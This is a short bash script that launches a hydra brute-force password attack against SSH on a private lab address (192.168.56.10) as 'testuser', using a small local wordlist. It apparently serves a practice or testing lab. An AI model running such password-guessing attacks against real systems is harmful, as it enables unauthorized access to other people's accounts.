#!/bin/bash
DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
hydra -l testuser -P "$DIR/wordlists/small_passwords.txt" ssh://192.168.56.10 -t 4
